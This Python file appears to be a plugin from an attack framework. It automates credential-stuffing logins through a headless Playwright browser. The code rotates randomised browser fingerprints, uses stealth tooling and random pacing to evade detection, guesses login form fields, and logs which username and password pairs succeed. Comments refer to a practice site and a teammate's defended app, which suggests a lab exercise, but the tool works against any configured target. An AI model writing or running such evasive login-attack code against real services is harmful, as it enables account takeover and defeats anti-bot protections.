import asyncio
import time
import random
import os
import json
from playwright.async_api import async_playwright
from core.base_plugin import BaseAttackPlugin
from utils.fingerprint_mgr import FingerprintManager

# --- INDUSTRIAL COMPATIBILITY FIX ---
import playwright_stealth

class StealthBrowser(BaseAttackPlugin):
    def __init__(self, config):
        super().__init__("StealthBrowser", config)
        self.limit = asyncio.Semaphore(1) 
        self.processed_count = 0

    async def run(self, credentials_chunk):
        self.is_running = True
        self.results = []
        is_docker = os.getenv("IS_DOCKER", "false").lower() == "true"
        
        async with async_playwright() as p:
            browser = await p.chromium.launch(
                headless=True if is_docker else False, 
                slow_mo=50
            )
            
            for user, pwd in credentials_chunk:
                wait_time = random.randint(3, 7) # Reduced jitter for testing
                print(f"[*] Pacing: Waiting {wait_time}s...")
                await asyncio.sleep(wait_time)
                await self._execute_attempt(browser, user, pwd)
                
            await browser.close()
        
        self.is_running = False
        return self.results

    async def _execute_attempt(self, browser, user, pwd):
        async with self.limit:
            profile = FingerprintManager.get_random_profile()
            context = await browser.new_context(
                user_agent=profile.get('user_agent'),
                viewport=profile.get('viewport'),
                device_scale_factor=profile.get('device_scale_factor', 1)
            )
            page = await context.new_page()

            try:
                start_ts = time.time()
                target_api = self.config.get('target_url')
                entry_ui = self.config.get('entry_url', target_api)
                
                print(f"[*] Navigating to {entry_ui}...")
                await page.goto(entry_ui, wait_until="networkidle")
                
                # 1. FIELD DETECTION (Heuristic)
                u_f = self.config['fields'].get('username_field')
                p_f = self.config['fields'].get('password_field')

                # Fallback to standard selectors if Analyzer failed
                u_selector = f"input[name='{u_f}']" if u_f and u_f != "None" else "input[type='text'], input[type='email'], input[name*='user']"
                p_selector = f"input[name='{p_f}']" if p_f and p_f != "None" else "input[type='password']"

                await page.wait_for_selector(u_selector, timeout=5000)
                await page.fill(u_selector, user)
                await page.fill(p_selector, pwd)

                # 2. DYNAMIC LOGIN BUTTON DETECTION (The Fix)
                # Instead of #login-btn, we try multiple common selectors
                submit_selectors = [
                    "button[type='submit']", 
                    "input[type='submit']", 
                    "#login-btn", # Teammate's Fortress
                    ".radius",    # 'The Internet' herokuapp
                    "text='Login'",
                    "text='Sign In'"
                ]
                
                login_button = None
                for selector in submit_selectors:
                    try:
                        btn = page.locator(selector).first
                        if await btn.is_visible():
                            login_button = btn
                            break
                    except: continue

                if not login_button:
                    print("[!] No standard login button found. Attempting 'Enter' key fallback.")
                    await page.keyboard.press("Enter")
                else:
                    # Check if it's the specific Fortress PoW button
                    btn_id = await login_button.get_attribute("id")
                    if btn_id == "login-btn":
                        print("[*] PoW Challenge Detected. Waiting for solution...")
                    
                    await login_button.click()

                # 3. SUCCESS/REDIRECT DETECTION
                # We wait for the URL to change OR common success keywords
                try:
                    await page.wait_for_function(
                        "() => window.location.href.includes('secure') || "
                        "window.location.href.includes('dashboard') || "
                        "document.body.innerText.toLowerCase().includes('welcome') || "
                        "document.body.innerText.toLowerCase().includes('invalid')", 
                        timeout=10000
                    )
                except: pass

                content = (await page.content()).lower()
                final_url = page.url.lower()
                
                is_success = ("welcome" in content or "secure" in final_url or "logout" in content)
                if "invalid" in content or "failed" in content:
                    is_success = False
                
                res_str = "SUCCESS" if is_success else "FAILED"
                print(f"[!] [RESULT] {user:15} | {res_str}")

                self.results.append({
                    "user": user, "pass": pwd, "status": 200,
                    "time": round((time.time() - start_ts) * 1000, 2), 
                    "result": res_str
                })
                self.processed_count += 1

            except Exception as e:
                print(f"[-] Execution Error: {str(e)[:50]}")
            finally:
                await context.close()

    def get_status(self):
        return {"processed": self.processed_count, "running": self.is_running}